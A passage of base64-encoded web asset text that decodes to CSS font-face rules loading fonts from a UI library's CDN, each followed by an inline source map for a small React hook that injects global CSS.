ElHbHVjMlZ5ZEdWa0xpQk9UMVJGT2lCU1pXRmpkQ0JvYjI5cmN5QmpZVzV1YjNRZ1ltVWdZMjl1WkdsMGFXOXVZV3hzZVNCbGVHVmpkWFJsWkN3Z2MyOGdkR2hwY3lCaWIyOXNaV0Z1WEc0Z0tpQnBjeUJ3Y205MmFXUmxaQ0JoY3lCaElHMWxZVzV6SUc5bUlHUjVibUZ0YVdOaGJHeDVJSFZ3WkdGMGFXNW5JSGRvWlhSb1pYSWdiM0lnYm05MElIUm9aU0J3Y205MmFXUmxaQ0JEVTFNZ2NuVnNaWE5jYmlBcUlITm9iM1ZzWkNCaVpTQjFjMlZrTGx4dUlDb3ZYRzVqYjI1emRDQjFjMlZIYkc5aVlXeERjM01nUFNBb1oyeHZZbUZzUTNOekxDQjFjMlZTZFd4bGN5QTlJSFJ5ZFdVcElEMCtJSHRjYmlBZ1kyOXVjM1FnUjJ4dlltRnNRM056Uld4bGJXVnVkQ0E5SUhWelpWSmxaaWhrYjJOMWJXVnVkQzVqY21WaGRHVkZiR1Z0Wlc1MEtDZGthWFluS1NsY2JseHVJQ0IxYzJWRlptWmxZM1FvS0NrZ1BUNGdlMXh1SUNBZ0lHTnZibk4wSUhKbGJtUmxjbFJoY21kbGRDQTlJRWRzYjJKaGJFTnpjMFZzWlcxbGJuUXVZM1Z5Y21WdWRGeHVYRzRnSUNBZ2FXWWdLSFZ6WlZKMWJHVnpLU0I3WEc0Z0lDQWdJQ0JTWldGamRFUlBUUzV5Wlc1a1pYSW9QRWRzYjJKaGJDQnpkSGxzWlhNOWUyTnpjeWhuYkc5aVlXeERjM01wZlNBdlBpd2djbVZ1WkdWeVZHRnlaMlYwS1Z4dVhHNGdJQ0FnSUNCeVpYUjFjbTRnS0NrZ1BUNGdVbVZoWTNSRVQwMHVkVzV0YjNWdWRFTnZiWEJ2Ym1WdWRFRjBUbTlrWlNoeVpXNWtaWEpVWVhKblpYUXBYRzRnSUNBZ2ZWeHVYRzRnSUNBZ2NtVjBkWEp1SUNncElEMCtJSHQ5WEc0Z0lIMHNJRnRuYkc5aVlXeERjM01zSUhWelpWSjFiR1Z6WFNsY2JuMWNibHh1Wlhod2IzSjBJR1JsWm1GMWJIUWdkWE5sUjJ4dlltRnNRM056WEc0aVhYMD0gKi9cclxuXHJcblxyXG5AZm9udC1mYWNlIHtcclxuICAgIGZvbnQtZmFtaWx5OiBcIlRBX3NvdXJpbl9mdWRlXzAyXCI7XHJcbiAgICBmb250LXN0eWxlOiBub3JtYWw7XHJcbiAgICBmb250LXdlaWdodDogbm9ybWFsO1xyXG4gICAgc3JjOiB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvVEFfc291cmluX2Z1ZGVfMDIudHRmXCIpXHJcbiAgICAgICAgZm9ybWF0KFwidHJ1ZXR5cGVcIik7XHJcbn0gLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2NoYXJzZXQ9dXRmLTg7YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk0dUx5NHVMeTR1THk0dUwzTnlZeTlwYm5SbGNtNWhiQzlvYjI5cmN5OTFjMlZIYkc5aVlXeERjM011YW5NaVhTd2libUZ0WlhNaU9sdGRMQ0p0WVhCd2FXNW5jeUk2SWtGQk1FSnpReUlzSW1acGJHVWlPaUl1TGk4dUxpOHVMaTh1TGk5emNtTXZhVzUwWlhKdVlXd3ZhRzl2YTNNdmRYTmxSMnh2WW1Gc1EzTnpMbXB6SWl3aWMyOTFjbU5sYzBOdmJuUmxiblFpT2xzaWFXMXdiM0owSUZKbFlXTjBMQ0I3SUhWelpVVm1abVZqZEN3Z2RYTmxVbVZtSUgwZ1puSnZiU0FuY21WaFkzUW5YRzVjYm1sdGNHOXlkQ0JTWldGamRFUlBUU0JtY205dElDZHlaV0ZqZEMxa2IyMG5YRzVwYlhCdmNuUWdleUJIYkc5aVlXd3NJR056Y3lCOUlHWnliMjBnSjBCbGJXOTBhVzl1TDJOdmNtVW5YRzVwYlhCdmNuUWdleUJrYjJOMWJXVnVkQ0I5SUdaeWIyMGdKeTR1THk0dUwzTjFjSEJ2Y25RdlYyVmlRVkJKSjF4dVhHNHZLaXBjYmlBcUlFRWdZM1Z6ZEc5dElGSmxZV04wSUdodmIyc2dkR2hoZENCcGJuTmxjblJ6SUVOVFV5QnBiblJ2SUhSb1pTQkVUMDBzSUhWelpXWjFiQ0JtYjNJZ1lXUmthVzVuWEc0Z0tpQkRVMU1nY21WelpYUnpJQzhnYm05eWJXRnNhWHBoZEdsdmJpQXZJR0poYzJVZ2MzUjViR1Z6TGx4dUlDcGNiaUFxSUZkb1pXNGdkR2hsSUdOdmJYQnZibVZ1ZENCMWMybHVaeUIwYUdseklHaHZiMnNnYVhNZ2RXNXRiM1Z1ZEdWa0xDQjBhR1VnUTFOVElIUm9ZWFFnZDJGeklHbHVjMlZ5ZEdWa1hHNGdLaUJwY3lCeVpXMXZkbVZrSUdGeklIQmhjblFnYjJZZ2FYUnpJR05zWldGdWRYQXVYRzRnS2x4dUlDb2dRSEJoY21GdElIdHpkSEpwYm1kOUlHZHNiMkpoYkVOemN5QXRJRUVnYzNSeWFXNW5JR052Ym5SaGFXNXBibWNnUTFOVElISjFiR1Z6SUhSdklHSmxJR2x1YzJWeWRHVmtJR2x1ZEc4Z2RHaGxJRVJQVFM1Y2JpQXFJRUJ3WVhKaGJTQjdZbTl2YkdWaGJuMGdXM1Z6WlZKMWJHVnpQWFJ5ZFdWZElDMGdRU0JpYjI5c1pXRnVJSE53WldOcFpubHBibWNnZDJobGRHaGxjaUJ2Y2lCdWIzUWdkR2hsSUhCeWIzWnBaR1ZrSUhOMGVXeGxjMXh1SUNvZ2MyaHZkV3hrSUdKbElHbHVjMlZ5ZEdWa0xpQk9UMVJGT2lCU1pXRmpkQ0JvYjI5cmN5QmpZVzV1YjNRZ1ltVWdZMjl1WkdsMGFXOXVZV3hzZVNCbGVHVmpkWFJsWkN3Z2MyOGdkR2hwY3lCaWIyOXNaV0Z1WEc0Z0tpQnBjeUJ3Y205MmFXUmxaQ0JoY3lCaElHMWxZVzV6SUc5bUlHUjVibUZ0YVdOaGJHeDVJSFZ3WkdGMGFXNW5JSGRvWlhSb1pYSWdiM0lnYm05MElIUm9aU0J3Y205MmFXUmxaQ0JEVTFNZ2NuVnNaWE5jYmlBcUlITm9iM1ZzWkNCaVpTQjFjMlZrTGx4dUlDb3ZYRzVqYjI1emRDQjFjMlZIYkc5aVlXeERjM01nUFNBb1oyeHZZbUZzUTNOekxDQjFjMlZTZFd4bGN5QTlJSFJ5ZFdVcElEMCtJSHRjYmlBZ1kyOXVjM1FnUjJ4dlltRnNRM056Uld4bGJXVnVkQ0E5SUhWelpWSmxaaWhrYjJOMWJXVnVkQzVqY21WaGRHVkZiR1Z0Wlc1MEtDZGthWFluS1NsY2JseHVJQ0IxYzJWRlptWmxZM1FvS0NrZ1BUNGdlMXh1SUNBZ0lHTnZibk4wSUhKbGJtUmxjbFJoY21kbGRDQTlJRWRzYjJKaGJFTnpjMFZzWlcxbGJuUXVZM1Z5Y21WdWRGeHVYRzRnSUNBZ2FXWWdLSFZ6WlZKMWJHVnpLU0I3WEc0Z0lDQWdJQ0JTWldGamRFUlBUUzV5Wlc1a1pYSW9QRWRzYjJKaGJDQnpkSGxzWlhNOWUyTnpjeWhuYkc5aVlXeERjM01wZlNBdlBpd2djbVZ1WkdWeVZHRnlaMlYwS1Z4dVhHNGdJQ0FnSUNCeVpYUjFjbTRnS0NrZ1BUNGdVbVZoWTNSRVQwMHVkVzV0YjNWdWRFTnZiWEJ2Ym1WdWRFRjBUbTlrWlNoeVpXNWtaWEpVWVhKblpYUXBYRzRnSUNBZ2ZWeHVYRzRnSUNBZ2NtVjBkWEp1SUNncElEMCtJSHQ5WEc0Z0lIMHNJRnRuYkc5aVlXeERjM01zSUhWelpWSjFiR1Z6WFNsY2JuMWNibHh1Wlhod2IzSjBJR1JsWm1GMWJIUWdkWE5sUjJ4dlltRnNRM056WEc0aVhYMD0gKi9cclxuXHJcblxyXG5AZm9udC1mYWNlIHtcclxuICAgIGZvbnQtZmFtaWx5OiBcIlRBX3l1YmlfaHlvanVuX2thaXN5b1wiO1xyXG4gICAgZm9udC1zdHlsZTogbm9ybWFsO1xyXG4gICAgZm9udC13ZWlnaHQ6IG5vcm1hbDtcclxuICAgIHNyYzogdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wL1RBX3l1YmlfaHlvanVuX2thaXN5by50dGZcIilcclxuICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKTtcclxufSAvKiMgc291cmNlTWFwcGluZ1VSTD1kYXRhOmFwcGxpY2F0aW9uL2pzb247Y2hhcnNldD11dGYtODtiYXNlNjQsZXlKMlpYSnphVzl1SWpvekxDSnpiM1Z5WTJWeklqcGJJaTR1THk0dUx5NHVMeTR1TDNOeVl5OXBiblJsY201aGJDOW9iMjlyY3k5MWMyVkhiRzlpWVd4RGMzTXVhbk1pWFN3aWJtRnRaWE1pT2x0ZExDSnRZWEJ3YVc1bmN5STZJa0ZCTUVKelF5SXNJbVpwYkdVaU9pSXVMaTh1TGk4dUxpOHVMaTl6Y21NdmFXNTBaWEp1WVd3dmFHOXZhM012ZFhObFIyeHZZbUZzUTNOekxtcHpJaXdpYzI5MWNtTmxjME52Ym5SbGJuUWlPbHNpYVcxd2IzSjBJRkpsWVdOMExDQjdJSFZ6WlVWbVptVmpkQ3dnZFhObFVtVm1JSDBnWm5KdmJTQW5jbVZoWTNRblhHNWNibWx0Y0c5eWRDQlNaV0ZqZEVSUFRTQm1jbTl0SUNkeVpXRmpkQzFrYjIwblhHNXBiWEJ2Y25RZ2V5QkhiRzlpWVd3c0lHTnpjeUI5SUdaeWIyMGdKMEJsYlc5MGFXOXVMMk52Y21VblhHNXBiWEJ2Y25RZ2V5QmtiMk4xYldWdWRDQjlJR1p5YjIwZ0p5NHVMeTR1TDNOMWNIQnZjblF2VjJWaVFWQkpKMXh1WEc0dktpcGNiaUFxSUVFZ1kzVnpkRzl0SUZKbFlXTjBJR2h2YjJzZ2RHaGhkQ0JwYm5ObGNuUnpJRU5UVXlCcGJuUnZJSFJvWlNCRVQwMHNJSFZ6WldaMWJDQm1iM0lnWVdSa2FXNW5YRzRnS2lCRFUxTWdjbVZ6WlhSeklDOGdibTl5YldGc2FYcGhkR2x2YmlBdklHSmhjMlVnYzNSNWJHVnpMbHh1SUNwY2JpQXFJRmRvWlc0Z2RHaGxJR052YlhCdmJtVnVkQ0IxYzJsdVp5QjBhR2x6SUdodmIyc2dhWE1nZFc1dGIzVnVkR1ZrTENCMGFHVWdRMU5USUhSb1lYUWdkMkZ6SUdsdWMyVnlkR1ZrWEc0Z0tpQnBjeUJ5WlcxdmRtVmtJR0Z6SUhCaGNuUWdiMllnYVhSeklHTnNaV0Z1ZFhBdVhHNGdLbHh1SUNvZ1FIQmhjbUZ0SUh0emRISnBibWQ5SUdkc2IySmhiRU56Y3lBdElFRWdjM1J5YVc1bklHTnZiblJoYVc1cGJtY2dRMU5USUhKMWJHVnpJSFJ2SUdKbElHbHVjMlZ5ZEdWa0lHbHVkRzhnZEdobElFUlBUUzVjYmlBcUlFQndZWEpoYlNCN1ltOXZiR1ZoYm4wZ1czVnpaVkoxYkdWelBYUnlkV1ZkSUMwZ1FTQmliMjlzWldGdUlITndaV05wWm5scGJtY2dkMmhsZEdobGNpQnZjaUJ1YjNRZ2RHaGxJSEJ5YjNacFpHVmtJSE4wZVd4bGMxeHVJQ29nYzJodmRXeGtJR0psSUdsdWMyVnlkR1ZrTGlCT1QxUkZPaUJTWldGamRDQm9iMjlyY3lCallXNXViM1FnWW1VZ1kyOXVaR2wwYVc5dVlXeHNlU0JsZUdWamRYUmxaQ3dnYzI4Z2RHaHBjeUJpYjI5c1pXRnVYRzRnS2lCcGN5QndjbTkyYVdSbFpDQmhjeUJoSUcxbFlXNXpJRzltSUdSNWJtRnRhV05oYkd4NUlIVndaR0YwYVc1bklIZG9aWFJvWlhJZ2IzSWdibTkwSUhSb1pTQndjbTkyYVdSbFpDQkRVMU1nY25Wc1pYTmNiaUFxSUhOb2IzVnNaQ0JpWlNCMWMyVmtMbHh1SUNvdlhHNWpiMjV6ZENCMWMyVkhiRzlpWVd4RGMzTWdQU0FvWjJ4dlltRnNRM056TENCMWMyVlNkV3hsY3lBOUlIUnlkV1VwSUQwK0lIdGNiaUFnWTI5dWMzUWdSMnh2WW1Gc1EzTnpSV3hsYldWdWRDQTlJSFZ6WlZKbFppaGtiMk4xYldWdWRDNWpjbVZoZEdWRmJHVnRaVzUwS0Nka2FYWW5LU2xjYmx4dUlDQjFjMlZGWm1abFkzUW9LQ2tnUFQ0Z2UxeHVJQ0FnSUdOdmJuTjBJSEpsYm1SbGNsUmhjbWRsZENBOUlFZHNiMkpoYkVOemMwVnNaVzFsYm5RdVkzVnljbVZ1ZEZ4dVhHNGdJQ0FnYVdZZ0tIVnpaVkoxYkdWektTQjdYRzRnSUNBZ0lDQlNaV0ZqZEVSUFRTNXlaVzVrWlhJb1BFZHNiMkpoYkNCemRIbHNaWE05ZTJOemN5aG5iRzlpWVd4RGMzTXBmU0F2UGl3Z2NtVnVaR1Z5VkdGeVoyVjBLVnh1WEc0Z0lDQWdJQ0J5WlhSMWNtNGdLQ2tnUFQ0Z1VtVmhZM1JFVDAwdWRXNXRiM1Z1ZEVOdmJYQnZibVZ1ZEVGMFRtOWtaU2h5Wlc1a1pYSlVZWEpuWlhRcFhHNGdJQ0FnZlZ4dVhHNGdJQ0FnY21WMGRYSnVJQ2dwSUQwK0lIdDlYRzRnSUgwc0lGdG5iRzlpWVd4RGMzTXNJSFZ6WlZKMWJHVnpYU2xjYm4xY2JseHVaWGh3YjNKMElHUmxabUYxYkhRZ2RYTmxSMnh2WW1Gc1EzTnpYRzRpWFgwPSAqL1xyXG5cclxuXHJcbkBmb250LWZhY2Uge1xyXG4gICAgZm9udC1mYW1pbHk6IFwiSGVsdmV0aWNhIE5ldWVcIjtcclxuICAgIGZvbnQtc3R5bGU6IG5vcm1hbDtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9IZWx2ZXRpY2FOZXVlVzAxLTU1Um9tYS5lb3Q/I2llZml4XCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcImVtYmVkZGVkLW9wZW50eXBlXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9IZWx2ZXRpY2FOZXVlVzAxLTU1Um9tYS53b2ZmXCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcIndvZmZcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wL0hlbHZldGljYU5ldWVXMDEtNTVSb21hLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvSGVsdmV0aWNhTmV1ZVcwMS01NVJvbWEuc3ZnI0hlbHZldGljYU5ldWVcIilcclxuICAgICAgICAgICAgZm9ybWF0KFwic3ZnXCIpO1xyXG59IC8qIyBzb3VyY2VNYXBwaW5nVVJMPWRhdGE6YXBwbGljYXRpb24vanNvbjtjaGFyc2V0PXV0Zi04O2Jhc2U2NCxleUoyWlhKemFXOXVJam96TENKemIzVnlZMlZ6SWpwYklpNHVMeTR1THk0dUx5NHVMM055WXk5cGJuUmxjbTVoYkM5b2IyOXJjeTkxYzJWSGJHOWlZV3hEYzNNdWFuTWlYU3dpYm1GdFpYTWlPbHRkTENKdFlYQndhVzVuY3lJNklrRkJNRUp6UXlJc0ltWnBiR1VpT2lJdUxpOHVMaTh1TGk4dUxpOXpjbU12YVc1MFpYSnVZV3d2YUc5dmEzTXZkWE5sUjJ4dlltRnNRM056TG1weklpd2ljMjkxY21ObGMwTnZiblJsYm5RaU9sc2lhVzF3YjNKMElGSmxZV04wTENCN0lIVnpaVVZtWm1WamRDd2dkWE5sVW1WbUlIMGdabkp2YlNBbmNtVmhZM1FuWEc1Y2JtbHRjRzl5ZENCU1pXRmpkRVJQVFNCbWNtOXRJQ2R5WldGamRDMWtiMjBuWEc1cGJYQnZjblFnZXlCSGJHOWlZV3dzSUdOemN5QjlJR1p5YjIwZ0owQmxiVzkwYVc5dUwyTnZjbVVuWEc1cGJYQnZjblFnZXlCa2IyTjFiV1Z1ZENCOUlHWnliMjBnSnk0dUx5NHVMM04xY0hCdmNuUXZWMlZpUVZCSkoxeHVYRzR2S2lwY2JpQXFJRUVnWTNWemRHOXRJRkpsWVdOMElHaHZiMnNnZEdoaGRDQnBibk5sY25SeklFTlRVeUJwYm5SdklIUm9aU0JFVDAwc0lIVnpaV1oxYkNCbWIzSWdZV1JrYVc1blhHNGdLaUJEVTFNZ2NtVnpaWFJ6SUM4Z2JtOXliV0ZzYVhwaGRHbHZiaUF2SUdKaGMyVWdjM1I1YkdWekxseHVJQ3BjYmlBcUlGZG9aVzRnZEdobElHTnZiWEJ2Ym1WdWRDQjFjMmx1WnlCMGFHbHpJR2h2YjJzZ2FYTWdkVzV0YjNWdWRHVmtMQ0IwYUdVZ1ExTlRJSFJvWVhRZ2QyRnpJR2x1YzJWeWRHVmtYRzRnS2lCcGN5QnlaVzF2ZG1Wa0lHRnpJSEJoY25RZ2IyWWdhWFJ6SUdOc1pXRnVkWEF1WEc0Z0tseHVJQ29nUUhCaGNtRnRJSHR6ZEhKcGJtZDlJR2RzYjJKaGJFTnpjeUF0SUVFZ2MzUnlhVzVuSUdOdmJuUmhhVzVwYm1jZ1ExTlRJSEoxYkdWeklIUnZJR0psSUdsdWMyVnlkR1ZrSUdsdWRHOGdkR2hsSUVSUFRTNWNiaUFxSUVCd1lYSmhiU0I3WW05dmJHVmhibjBnVzNWelpWSjFiR1Z6UFhSeWRXVmRJQzBnUVNCaWIyOXNaV0Z1SUhOd1pXTnBabmxwYm1jZ2QyaGxkR2hsY2lCdmNpQnViM1FnZEdobElIQnliM1pwWkdWa0lITjBlV3hsYzF4dUlDb2djMmh2ZFd4a0lHSmxJR2x1YzJWeWRHVmtMaUJPVDFSRk9pQlNaV0ZqZENCb2IyOXJjeUJqWVc1dWIzUWdZbVVnWTI5dVpHbDBhVzl1WVd4c2VTQmxlR1ZqZFhSbFpDd2djMjhnZEdocGN5QmliMjlzWldGdVhHNGdLaUJwY3lCd2NtOTJhV1JsWkNCaGN5QmhJRzFsWVc1eklHOW1JR1I1Ym1GdGFXTmhiR3g1SUhWd1pHRjBhVzVuSUhkb1pYUm9aWElnYjNJZ2JtOTBJSFJvWlNCd2NtOTJhV1JsWkNCRFUxTWdjblZzWlhOY2JpQXFJSE5vYjNWc1pDQmlaU0IxYzJWa0xseHVJQ292WEc1amIyNXpkQ0IxYzJWSGJHOWlZV3hEYzNNZ1BTQW9aMnh2WW1Gc1EzTnpMQ0IxYzJWU2RXeGxjeUE5SUhSeWRXVXBJRDArSUh0Y2JpQWdZMjl1YzNRZ1IyeHZZbUZzUTNOelJXeGxiV1Z1ZENBOUlIVnpaVkpsWmloa2IyTjFiV1Z1ZEM1amNtVmhkR1ZGYkdWdFpXNTBLQ2RrYVhZbktTbGNibHh1SUNCMWMyVkZabVpsWTNRb0tDa2dQVDRnZTF4dUlDQWdJR052Ym5OMElISmxibVJsY2xSaGNtZGxkQ0E5SUVkc2IySmhiRU56YzBWc1pXMWxiblF1WTNWeWNtVnVkRnh1WEc0Z0lDQWdhV1lnS0hWelpWSjFiR1Z6S1NCN1hHNGdJQ0FnSUNCU1pXRmpkRVJQVFM1eVpXNWtaWElvUEVkc2IySmhiQ0J6ZEhsc1pYTTllMk56Y3lobmJHOWlZV3hEYzNNcGZTQXZQaXdnY21WdVpHVnlWR0Z5WjJWMEtWeHVYRzRnSUNBZ0lDQnlaWFIxY200Z0tDa2dQVDRnVW1WaFkzUkVUMDB1ZFc1dGIzVnVkRU52YlhCdmJtVnVkRUYwVG05a1pTaHlaVzVrWlhKVVlYSm5aWFFwWEc0Z0lDQWdmVnh1WEc0Z0lDQWdjbVYwZFhKdUlDZ3BJRDArSUh0OVhHNGdJSDBzSUZ0bmJHOWlZV3hEYzNNc0lIVnpaVkoxYkdWelhTbGNibjFjYmx4dVpYaHdiM0owSUdSbFptRjFiSFFnZFhObFIyeHZZbUZzUTNOelhHNGlYWDA9ICovXHJcblxyXG5cclxuQGZvbnQtZmFjZSB7XHJcbiAgICBmb250LWZhbWlseTogXCJIZWx2ZXRpY2EgTmV1ZVwiO1xyXG4gICAgZm9udC1zdHlsZTogbm9ybWFsO1xyXG4gICAgZm9udC13ZWlnaHQ6IGJvbGQ7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9IZWx2ZXRpY2FOZXVlVzAxLTc1Qm9sZC5lb3Q/I2llZml4XCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcImVtYmVkZGVkLW9wZW50eXBlXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9IZWx2ZXRpY2FOZXVlVzAxLTc1Qm9sZC53b2ZmXCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcIndvZmZcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wL0hlbHZldGljYU5ldWVXMDEtNzVCb2xkLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvSGVsdmV0aWNhTmV1ZVcwMS03NUJvbGQuc3ZnI0hlbHZldGljYU5ldWVcIilcclxuICAgICAgICAgICAgZm9ybWF0KFwic3ZnXCIpO1xyXG59IC8qIyBzb3VyY2VNYXBwaW5nVVJMPWRhdGE6YXBwbGljYXRpb24vanNvbjtjaGFyc2V0PXV0Zi04O2Jhc2U2NCxleUoyWlhKemFXOXVJam96TENKemIzVnlZMlZ6SWpwYklpNHVMeTR1THk0dUx5NHVMM055WXk5cGJuUmxjbTVoYkM5b2IyOXJjeTkxYzJWSGJHOWlZV3hEYzNNdWFuTWlYU3dpYm1GdFpYTWlPbHRkTENKdFlYQndhVzVuY3lJNklrRkJNRUp6UXlJc0ltWnBiR1VpT2lJdUxpOHVMaTh1TGk4dUxpOXpjbU12YVc1MFpYSnVZV3d2YUc5dmEzTXZkWE5sUjJ4dlltRnNRM056TG1weklpd2ljMjkxY21ObGMwTnZiblJsYm5RaU9sc2lhVzF3YjNKMElGSmxZV04wTENCN0lIVnpaVVZtWm1WamRDd2dkWE5sVW1WbUlIMGdabkp2YlNBbmNtVmhZM1FuWEc1Y2JtbHRjRzl5ZENCU1pXRmpkRVJQVFNCbWNtOXRJQ2R5WldGamRDMWtiMjBuWEc1cGJYQnZjblFnZXlCSGJHOWlZV3dzSUdOemN5QjlJR1p5YjIwZ0owQmxiVzkwYVc5dUwyTnZjbVVuWEc1cGJYQnZjblFnZXlCa2IyTjFiV1Z1ZENCOUlHWnliMjBnSnk0dUx5NHVMM04xY0hCdmNuUXZWMlZpUVZCSkoxeHVYRzR2S2lwY2JpQXFJRUVnWTNWemRHOXRJRkpsWVdOMElHaHZiMnNnZEdoaGRDQnBibk5sY25SeklFTlRVeUJwYm5SdklIUm9aU0JFVDAwc0lIVnpaV1oxYkNCbWIzSWdZV1JrYVc1blhHNGdLaUJEVTFNZ2NtVnpaWFJ6SUM4Z2JtOXliV0ZzYVhwaGRHbHZiaUF2SUdKaGMyVWdjM1I1YkdWekxseHVJQ3BjYmlBcUlGZG9aVzRnZEdobElHTnZiWEJ2Ym1WdWRDQjFjMmx1WnlCMGFHbHpJR2h2YjJzZ2FYTWdkVzV0YjNWdWRHVmtMQ0IwYUdVZ1ExTlRJSFJvWVhRZ2QyRnpJR2x1YzJWeWRHVmtYRzRnS2lCcGN5QnlaVzF2ZG1Wa0lHRnpJSEJoY25RZ2IyWWdhWFJ6SUdOc1pXRnVkWEF1WEc0Z0tseHVJQ29nUUhCaGNtRnRJSHR6ZEhKcGJtZDlJR2RzYjJKaGJFTnpjeUF0SUVFZ2MzUnlhVzVuSUdOdmJuUmhhVzVwYm1jZ1ExTlRJSEoxYkdWeklIUnZJR0psSUdsdWMyVnlkR1ZrSUdsdWRHOGdkR2hsSUVSUFRTNWNiaUFxSUVCd1lYSmhiU0I3WW05dmJHVmhibjBnVzNWelpWSjFiR1Z6UFhSeWRXVmRJQzBnUVNCaWIyOXNaV0Z1SUhOd1pXTnBabmxwYm1jZ2QyaGxkR2hsY2lCdmNpQnViM1FnZEdobElIQnliM1pwWkdWa0lITjBlV3hsYzF4dUlDb2djMmh2ZFd4a0lHSmxJR2x1YzJWeWRHVmtMaUJPVDFSRk9pQlNaV0ZqZENCb2IyOXJjeUJqWVc1dWIzUWdZbVVnWTI5dVpHbDBhVzl1WVd4c2VTQmxlR1ZqZFhSbFpDd2djMjhnZEdocGN5QmliMjlzWldGdVhHNGdLaUJwY3lCd2NtOTJhV1JsWkNCaGN5QmhJRzFsWVc1eklHOW1JR1I1Ym1GdGFXTmhiR3g1SUhWd1pHRjBhVzVuSUhkb1pYUm9aWElnYjNJZ2JtOTBJSFJvWlNCd2NtOTJhV1JsWkNCRFUxTWdjblZzWlhOY2JpQXFJSE5vYjNWc1pDQmlaU0IxYzJWa0xseHVJQ292WEc1amIyNXpkQ0IxYzJWSGJHOWlZV3hEYzNNZ1BTQW9aMnh2WW1Gc1EzTnpMQ0IxYzJWU2RXeGxjeUE5SUhSeWRXVXBJRDArSUh0Y2JpQWdZMjl1YzNRZ1IyeHZZbUZzUTNOelJXeGxiV1Z1ZENBOUlIVnpaVkpsWmloa2IyTjFiV1Z1ZEM1amNtVmhkR1ZGYkdWdFpXNTBLQ2RrYVhZbktTbGNibHh1SUNCMWMyVkZabVpsWTNRb0tDa2dQVDRnZTF4dUlDQWdJR052Ym5OMElISmxibVJsY2xSaGNtZGxkQ0E5SUVkc2IySmhiRU56YzBWc1pXMWxiblF1WTNWeWNtVnVkRnh1WEc0Z0lDQWdhV1lnS0hWelpWSjFiR1Z6S1NCN1hHNGdJQ0FnSUNCU1pXRmpkRVJQVFM1eVpXNWtaWElvUEVkc2IySmhiQ0J6ZEhsc1pYTTllMk56Y3lobmJHOWlZV3hEYzNNcGZTQXZQaXdnY21WdVpHVnlWR0Z5WjJWMEtWeHVYRzRnSUNBZ0lDQnlaWFIxY200Z0tDa2dQVDRnVW1WaFkzUkVUMDB1ZFc1dGIzVnVkRU52YlhCdmJtVnVkRUYwVG05a1pTaHlaVzVrWlhKVVlYSm5aWFFwWEc0Z0lDQWdmVnh1WEc0Z0lDQWdjbVYwZFhKdUlDZ3BJRDArSUh0OVhHNGdJSDBzSUZ0bmJHOWlZV3hEYzNNc0lIVnpaVkoxYkdWelhTbGNibjFjYmx4dVpYaHdiM0owSUdSbFptRjFiSFFnZFhObFIyeHZZbUZzUTNOelhHNGlYWDA9ICovXHJcblxyXG5cclxuQGZvbnQtZmFjZSB7XHJcbiAgICBmb250LWZhbWlseTogXCJNYXZlbiBQcm9cIjtcclxuICAgIGZvbnQtc3R5bGU6IG5vcm1hbDtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbiAgICBzcmM6IHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9tYXZlbl9wcm9fcmVndWxhci5lb3Q/I2llZml4XCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcImVtYmVkZGVkLW9wZW50eXBlXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9tYXZlbl9wcm9fcmVndWxhci53b2ZmXCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcIndvZmZcIiksXHJcbiAgICAgICAgdXJsKFwiaHR0cHM6Ly9kb2N1Y2RuLWEuYWthbWFpaGQubmV0L29saXZlL2ZvbnRzLzIuOC4wL21hdmVuX3Byb19yZWd1bGFyLnR0ZlwiKVxyXG4gICAgICAgICAgICBmb3JtYXQoXCJ0cnVldHlwZVwiKSxcclxuICAgICAgICB1cmwoXCJodHRwczovL2RvY3VjZG4tYS5ha2FtYWloZC5uZXQvb2xpdmUvZm9udHMvMi44LjAvbWF2ZW5fcHJvX3JlZ3VsYXIub3RmXCIpXHJcbiAgICAgICAgICAgIGZvcm1hdChcIm9wZW50eXBlXCIpLFxyXG4gICAgICAgIHVybChcImh0dHBzOi8vZG9jdWNkbi1hLmFrYW1haWhkLm5ldC9vbGl2ZS9mb250cy8yLjguMC9tYXZlbl9wc